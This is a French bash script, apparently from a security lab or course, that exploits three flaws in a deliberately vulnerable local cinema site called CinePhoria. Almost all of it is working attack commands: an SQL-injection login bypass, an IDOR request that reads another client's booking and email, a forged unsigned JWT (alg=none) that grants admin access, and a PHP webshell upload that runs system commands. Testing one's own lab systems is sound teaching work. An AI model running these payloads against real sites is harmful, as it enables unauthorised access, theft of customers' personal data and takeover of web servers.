#!/bin/bash
# Tests des failles 1 a 3 du site CinePhoria. A lancer sur debian37 : bash test_failles.sh
B=http://localhost/cinema
FORGE="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIn0"

echo "=== 0. Site en ligne ==="
curl -s -o /dev/null -w "HTTP %{http_code}\n" $B/

echo
echo "=== Faille 3 : mot de passe faible, login normal (alice/azerty) ==="
curl -s -i --data-urlencode "username=alice" --data-urlencode "password=azerty" $B/login.php | grep -iE "HTTP/|Location|Set-Cookie"

echo
echo "=== Faille 1a : SQLi - contournement du login SANS mot de passe ==="
curl -s -i --data-urlencode "username=admin' -- " --data-urlencode "password=x" $B/login.php | grep -iE "HTTP/|Location"
echo "(302 vers dashboard.php = connecte en admin sans mot de passe)"

echo
echo "=== Faille 1b : IDOR - alice lit la reservation de bob ==="
curl -s -c /tmp/ck.txt --data-urlencode "username=alice" --data-urlencode "password=azerty" $B/login.php -o /dev/null
curl -s -b /tmp/ck.txt "$B/reservation.php?id=2" | grep -iE "Client|@"
echo "(nom + email d'un AUTRE client affiches alors qu'on est alice)"

echo
echo "=== Faille 1c : JWT alg=none - token forge en cookie, acces admin (user_id=1) ==="
curl -s -b "token=$FORGE" $B/api.php
echo
echo "(reservations de l'admin renvoyees avec un token NON signe)"

echo
echo "=== Faille 2 : upload -> RCE (webshell execute en www-data) ==="
echo '<?php system($_GET["c"]); ?>' > /tmp/shell.php
curl -s -c /tmp/ck.txt --data-urlencode "username=alice" --data-urlencode "password=azerty" $B/login.php -o /dev/null
curl -s -b /tmp/ck.txt -F "justificatif=@/tmp/shell.php" $B/upload.php | grep -iE "uploads|enregistr"
echo "--- execution de la commande 'id' via le webshell ---"
curl -s "$B/uploads/shell.php?c=id"
echo
echo "=== FIN DES TESTS ==="
